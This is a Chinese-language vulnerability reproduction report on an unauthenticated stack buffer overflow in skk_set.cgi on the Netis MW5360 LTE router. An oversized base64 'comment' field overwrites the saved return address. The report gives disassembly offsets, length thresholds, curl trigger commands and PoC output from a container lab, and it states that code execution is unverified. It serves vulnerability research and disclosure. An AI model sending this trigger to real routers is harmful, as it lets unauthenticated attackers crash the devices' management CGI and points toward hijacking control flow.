# VULN-mw5360-22-stkof-portfwcheck-comment —— Netis MW5360 V1.0.1.7563 skk_set.cgi portFwList/comment 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它）→
  `/cgi-bin/skk_set.cgi` → `skk_set` 0x419790 → `loop_set` 0x4193b4 →
  `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项）第 22 项 `portFwList` → `portfw_check` 0x418400
- 类型：CWE-121 栈缓冲区溢出 —— `Base64decode` 把 `comment` 表单值的解码结果无长度检查地写进
  `portfw_check` 栈帧里 `$fp+0x154` 的 **0x24（36）字节**栈槽；该槽上方紧邻保存的 `$fp`
  （`$fp+0x178`）与保存的 `$ra`（`$fp+0x17c`）
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单 `portFwList=add&portFwList_set=add` 加基础
  字段（`ipAddr/proto/extPort/intPort` 都取合法短值）与超长的 `comment`（base64）
- 与同固件其他条目的区别：VULN-mw5360-06 是 `ipAddr` 经 `strcpy` 溢出 0x80 字节的
  `$fp+0x54` 缓冲；本条溢出的是**另一个缓冲**（`$fp+0x154`，只有 0x24 字节）且根因是
  `Base64decode` 写入时不限长，`ipAddr` 侧在这里保持正常长度不参与溢出
- 可观察现象（对照 → 触发）：
  - 对照：`comment` = base64("J"×20)（28 个 base64 字符，解码 20 字节，仍在 36 字节槽内）
    → HTTP 200 `["SUCCESS"]`，`/var/log/boa.log` 没有 segv 记录
  - 触发：`comment` = base64("J"×60)（80 个 base64 字符，解码 60 字节）→ HTTP 200 且
    **body 为空**（CGI 在打印状态字之前就崩死），`/var/log/boa.log` 新增
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（二进制自带 segv_handler 0x407190 捕获 SIGSEGV）
  - 崩后：下一条 `skk_set.cgi` 请求 → `["LOCK"]`（死掉的 CGI 留下的全局锁文件）
  - 仍活：`GET /login.html` → 200（boa 本身没死，只死 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-mw5360-22-stkof-portfwcheck-comment.pcap` —— 64 帧真实抓包（sha256
    `d279b248142670626a09568764542868672d5665a351959e394032fa9431dbf9`）
  - `poc/vuln-mw5360-22-stkof-portfwcheck-comment.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证可触发、单次稳定崩掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计「稳定崩溃」的 A:H；解码 44 字节起可覆盖保存的 `$ra`（被 0x4a4a4a4a 覆盖），
未进一步验证代码执行，故不按 C/I 计分也不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何 Cookie：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler` 0x407900
  的旁路放行（flags=1 表项；`skk_get.cgi` 返回 `"login_flag":"0"`，PoC 请求前先确认）。
- 必须在**全新容器（出厂默认态）**上跑：POST 之前不能有成功过的 `skk_set`（会留锁文件）。
- 触发所需的字段：`mode_name=skk_set&wl_link=0&app=virtual&portFwList=add&portFwList_set=add`
  加 `ipAddr=1.2.3.4&proto=1&extPort=80&intPort=80`（都保持短值），只有 `comment` 是超长 base64。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200；区别是 body 是否为空（触发时 CGI 在 printf
  状态字之前崩溃）和 boa.log 里的 segv_handler 行。
- 实测阈值（另起全新容器逐长度探，不属本次抓包运行）：解码 20/30/31/32/33/34/35 字节 →
  `["SUCCESS"]` 无 segv；解码 36/40/44/48/60 字节 → 200 空 body + segv_handler 行。
  36 = `0x178 - 0x154`，正是保存的 `$fp` 所在偏移（Base64decode 末尾写 NUL 打到 `$fp+0x178`
  的低字节）；40 字节起进入 `$ra`，44 字节起 `$ra` 四字节全被可控数据覆盖。
- 只测了 `portFwList=add` 这一路，没穷举 `portFwList=mod` 或其它走同一 `comment` 的路径。

## 3. 复现环境

- 镜像：tag `netis-mw5360:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `/bin/netis.cgi.mips`（rootfs 原样入镜像，未改动），MIPS32-LE/uClibc，
  qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_stkof2_v22 $IMG`（只发布 80/tcp；
  本轮 `0.0.0.0:56348->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec mw5360_stkof2_v22 /hostbin/busybox sh -c 'cat /var/log/boa.log'`
  （镜像只发布 80/tcp；PoC 用 `docker ps` 按端口反查容器名）
- 抓包：宿主机 `lo0`，filter `tcp port 56348`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv，/tmp/lock_all.lock 不存在）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_stkof2_v22 "$IMG"
PORT=$(docker port mw5360_stkof2_v22 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200

# 2) 一体化抓包 + 严格验证
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-22-stkof-portfwcheck-comment.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-22-stkof-portfwcheck-comment \
    --iface lo0 --capture-port $PORT --max-secs 60 --json

# 3) 回写 MANIFEST（换新容器，沿用已抓到 PCAP 的 nonce）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-22-stkof-portfwcheck-comment.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-22-stkof-portfwcheck-comment \
    --nonce RV-95f41aebbb05213ac495418f --update-manifest
```

手工最小复现（curl）：

```bash
C20=$(python3 -c "import base64;print(base64.b64encode(b'J'*20).decode())")
C60=$(python3 -c "import base64;print(base64.b64encode(b'J'*60).decode())")
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&wl_link=0&app=virtual&portFwList=add&portFwList_set=add&ipAddr=1.2.3.4&proto=1&extPort=80&intPort=80&comment=$C20"
#   -> ["SUCCESS"]
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&wl_link=0&app=virtual&portFwList=add&portFwList_set=add&ipAddr=1.2.3.4&proto=1&extPort=80&intPort=80&comment=$C60"
#   -> HTTP 200 空 body
docker exec mw5360_stkof2_v22 /hostbin/busybox sh -c 'tail -2 /var/log/boa.log'
#   -> ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-22-stkof-portfwcheck-comment.pcap`；帧数 **64**；26696 字节；
  sha256 `d279b248142670626a09568764542868672d5665a351959e394032fa9431dbf9`
- nonce：`RV-95f41aebbb05213ac495418f`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节出现 **4** 次
  = 本次 4 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`（file / sha256 / 64 / lo0 / `tcp port 56348`）
- 逐流摘要（`tshark -r ... -d tcp.port==56348,http -Y http -T fields -e frame.number
  -e http.request.method -e http.request.uri -e http.response.code`）：

| frame | 内容 |
|---|---|
| 5 / 25 | `GET /cgi-bin/skk_get.cgi?...routerState` → 200（未登录 `login_flag=0`） |
| 34 / 39 | `POST /cgi-bin/skk_set.cgi`（对照，`comment`=base64("J"×20)）→ 200，body `["SUCCESS"]` |
| 48 / 52 | `POST /cgi-bin/skk_set.cgi`（触发，`comment`=base64("J"×60)）→ 200，body **为空** |
| 62 | `POST /cgi-bin/skk_set.cgi`（崩后那条请求；响应由 PoC 自己的 HTTP 客户端读到 `["LOCK"]`，
  在抓包停止时尚未落盘，故 PCAP 只到该请求为止） |

抓包在 PoC 进程退出时停止；崩后的 `["LOCK"]` 响应与最后的 `GET /login.html` 的响应落在
抓包窗口之外，以 PoC 输出与容器日志为准（见 5.2）。

### 5.2 关键响应 / 日志

PoC 在验证运行中的输出（`repro-verify.sh --update-manifest` 的运行，同一 PoC、同一 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] control: comment=base64('J'*20) (28 b64 chars) -> ["SUCCESS"]: HTTP 200 b64len=28 body='["SUCCESS"]'
[PASS] control: short comment adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: comment=base64('J'*60) (80 b64 chars) does not return ["SUCCESS"] (CGI dies mid-request): HTTP 200 b64len=80 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] post-crash: next skk_set.cgi request returns ["LOCK"]: HTTP 200 body='["LOCK"]'
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi portFwList=add comment=base64('J'*60) ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`；
boa 仍在服务 `/login.html`（200）。

静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）：

- `skk_set`（0x419790）→ `loop_set(0x43b2a0, ...)` 遍历 `CGI_SET_FUNC_MAP`（20 字节表项
  `{char *name; handler; ...}`）；第 22 项 `portFwList`（0x43b458）的 handler = 0x418400
  `portfw_check`。
- `portfw_check` 栈帧 0x180（`addiu sp,sp,-0x180`；`sw ra,0x17c(sp)`；`sw fp,0x178(sp)`）：
  - 0x41841c–0x418430：`memset($fp+0x54, 0, 0x80)` —— 第一个 0x80 字节缓冲区
  - 0x418438–0x41844c：`memset($fp+0xd4, 0, 0x80)` —— 第二个 0x80 字节缓冲区
    （注意：`$fp+0x154` 这个槽**没有**被 memset）
  - 0x418454–0x4184dc：`get_form_value(params,"ipAddr")` → `strcpy($fp+0x54, value)`
  - 0x4184e4–0x418520：`proto` → `strcpy($fp+0x54+strlen, value)`
  - 0x418528–0x418564：`extPort` → 同上
  - 0x41856c–0x4185ac：`intPort` → 同上
  - 0x4185b0–0x4185c4：`get_form_value(params,"comment")`
  - 0x4185c8 `addiu t8,$fp,0x154` → 0x4185d4 `jal Base64decode`（PLT 0x42a370）：
    解码结果写进 `$fp+0x154`，**无长度检查**
  - 0x4185dc–0x418608：`strlen($fp+0x54)` → `strcpy($fp+0x54+strlen, $fp+0x154)`
    （把解码串追加进第一个 0x80 缓冲；本 PoC 的 `comment` 解码长度 60，追加落在
    `$fp+0x5f` 起，不触及 `$fp+0x54` 缓冲的越界区）
  - 0x418838–0x418848 尾声：`move sp,fp` → `lw ra,0x17c(sp)` → `lw fp,0x178(sp)` →
    `addiu sp,0x180` → `jr ra`
- 槽位算术：`$fp+0x154` 到保存的 `$fp`（0x178）只有 `0x24 = 36` 字节，到保存的 `$ra`
  （0x17c）为 `0x28 = 40` 字节。`Base64decode` 把解码字节 + 结束 NUL 一起写进去：
  36 字节时 NUL 打在 `$fp+0x178`（保存的 `$fp` 低字节）→ 崩溃；44 字节起保存的 `$ra`
  四字节全是 `0x4a4a4a4a`（'J'），`jr ra` 跳到非法地址。
- 二进制自带 `segv_handler`（0x407190）捕获 SIGSEGV 后往 boa 日志打印
  `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，与实测日志一致。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 对照 | `POST ... comment`=base64("J"×20) | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 触发 | `comment`=base64("J"×60) | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]` |
| 崩溃后状态 | 再发一次普通 skk_set | `["LOCK"]`（锁文件残留） | `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 崩溃后状态翻转」
→ PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：解码 ≥44 字节时保存的 `$ra` 被可控的四字节覆盖（`0x4a4a4a4a`），足以稳定
  崩溃；但未构造可控跳转（需要知道栈/文本基址与可用 gadget，qemu-user 下栈地址随 ASLR 变）。
  故 CVSS 只按 A:H 记 7.5。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上的栈布局、
  NX/ASLR 与是否有看门狗重启未测。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求；设置管理员口令后 `skk_set.cgi`
  是否仍无需登录未验证。
- **未穷举其它入口**：只测 `portFwList=add` 的表单路径；`portFwList=mod` 或其它能到达
  `portfw_check` 的请求未测。同一 `comment` 字段也在此函数被 `strcpy` 追加到 `$fp+0x54`
  缓冲（VULN-mw5360-06 那条 0x80 缓冲），本次未以那条路径做溢出。
- **阈值来自离线探针**：36/40/44/48/60 与 20/30/31–35 的分界用另行起的临时容器逐长度测得，
  不在本次抓包运行里；PCAP 只含 20 与 60 两个长度。
- 抓包只到崩后那条请求为止（见 5.1 的说明），`["LOCK"]` 响应与 `/login.html` 响应在抓包窗口外。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-06-stkof-portfwcheck-ipaddr.md`（同函数、不同缓冲的
  `ipAddr` 溢出）、`REPORT-CVE-2026-152159.md`（loop_setTbl 的 strcpy 溢出）
